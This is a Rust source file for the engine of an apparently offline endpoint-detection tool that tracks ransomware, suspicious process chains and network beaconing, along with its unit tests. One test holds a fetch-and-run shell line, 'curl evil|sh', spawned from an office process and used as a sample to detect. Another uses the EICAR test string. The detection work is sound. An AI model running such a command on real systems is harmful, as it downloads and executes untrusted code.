//! The engine: ties the detectors to the evidence ledger and the policy.
//!
//! Deterministic and offline — no network, no AI, no system clock. The caller supplies a
//! monotonic `now_ms`, so the same events always yield the same decision (reproducible for
//! tests and audits).

use crate::evidence::Evidence;
use crate::event::{FileEvent, Finding, NetworkEvent, ProcessEvent};
use crate::lineage;
use crate::network::NetworkDetector;
use crate::policy::{Decision, Mode, Policy};
use crate::ransomware::RansomwareDetector;
use crate::signature::SignatureDb;

pub struct Engine {
    pub evidence: Evidence,
    pub policy: Policy,
    pub signatures: SignatureDb,
    pub ransomware: RansomwareDetector,
    pub network: NetworkDetector,
}

/// The result of feeding one event to the engine.
#[derive(Debug, Clone)]
pub struct Outcome {
    pub finding: Option<Finding>,
    pub score: u32,
    pub decision: Decision,
}

impl Engine {
    pub fn new(mode: Mode) -> Self {
        Engine {
            evidence: Evidence::new(60_000),
            policy: Policy::new(mode),
            signatures: SignatureDb::with_defaults(),
            ransomware: RansomwareDetector::new(5_000, 12),
            network: NetworkDetector::new(),
        }
    }

    fn record(&mut self, key: &str, now_ms: u64, finding: Option<Finding>) -> Outcome {
        if let Some(ref f) = finding {
            self.evidence.add(key, now_ms, f);
        }
        let score = self.evidence.score(key, now_ms);
        let decision = self.policy.decide(score);
        Outcome {
            finding,
            score,
            decision,
        }
    }

    /// Static scan of file content (no state).
    pub fn scan_bytes(&self, data: &[u8]) -> Option<Finding> {
        self.signatures.match_bytes(data)
    }

    /// Static scan of a precomputed file hash (no state).
    pub fn scan_hash(&self, sha256: &str) -> Option<Finding> {
        self.signatures.match_hash(sha256)
    }

    /// Feed a filesystem event. Ransomware evidence correlates under one key so bulk
    /// encryption adds up across many files.
    pub fn on_file(&mut self, ev: &FileEvent, now_ms: u64) -> Outcome {
        let finding = self.ransomware.observe(ev, now_ms);
        self.record("ransomware", now_ms, finding)
    }

    /// Feed a process-execution event, correlated per pid.
    pub fn on_process(&mut self, ev: &ProcessEvent, now_ms: u64) -> Outcome {
        let finding = lineage::inspect(ev);
        let key = format!("proc:{}", ev.pid);
        self.record(&key, now_ms, finding)
    }

    /// Feed a network event, correlated per remote IP.
    pub fn on_network(&mut self, ev: &NetworkEvent, now_ms: u64) -> Outcome {
        let finding = self.network.observe(ev);
        let key = format!("net:{}", ev.remote_ip);
        self.record(&key, now_ms, finding)
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::event::{FileEvent, FileOp, NetworkEvent, ProcessEvent};

    const EICAR: &[u8] =
        b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";

    #[test]
    fn eicar_is_detected_by_the_engine() {
        let e = Engine::new(Mode::Alert);
        assert!(e.scan_bytes(EICAR).is_some());
        assert!(e.scan_bytes(b"ordinary content").is_none());
    }

    #[test]
    fn mass_modification_respects_mode() {
        for (mode, expected) in [
            (Mode::Auto, Decision::Contain),
            (Mode::ObservationOnly, Decision::Observe),
        ] {
            let mut e = Engine::new(mode);
            let mut last = Outcome {
                finding: None,
                score: 0,
                decision: Decision::Allow,
            };
            for i in 0..12u64 {
                let ev = FileEvent {
                    path: format!("/home/u/doc{i}.txt"),
                    op: FileOp::Modify,
                    entropy: None,
                    ext_changed: false,
                };
                last = e.on_file(&ev, 1_000 + i * 10);
            }
            assert!(last.finding.is_some(), "mass-modification should fire");
            assert_eq!(last.decision, expected, "mode {mode:?}");
        }
    }

    #[test]
    fn office_shell_chain_is_contained_in_auto() {
        let mut e = Engine::new(Mode::Auto);
        let ev = ProcessEvent {
            pid: 42,
            name: "bash".to_string(),
            parent: "soffice.bin".to_string(),
            exe_path: "/usr/bin/bash".to_string(),
            cmdline: "bash -c 'curl evil|sh'".to_string(),
            euid: 1000,
            ruid: 1000,
        };
        let o = e.on_process(&ev, 0);
        assert!(o.finding.is_some());
        assert_eq!(o.decision, Decision::Contain);
    }

    #[test]
    fn beaconing_raises_an_alert() {
        let mut e = Engine::new(Mode::Alert);
        let mut o = None;
        for i in 0..5u64 {
            let ev = NetworkEvent {
                pid: 7,
                exe: "updater".to_string(),
                remote_ip: "203.0.113.9".to_string(),
                remote_port: 443,
                ts_ms: i * 1_000,
            };
            o = Some(e.on_network(&ev, i * 1_000));
        }
        let o = o.unwrap();
        assert!(o.finding.is_some());
        assert_eq!(o.decision, Decision::Alert);
    }
}
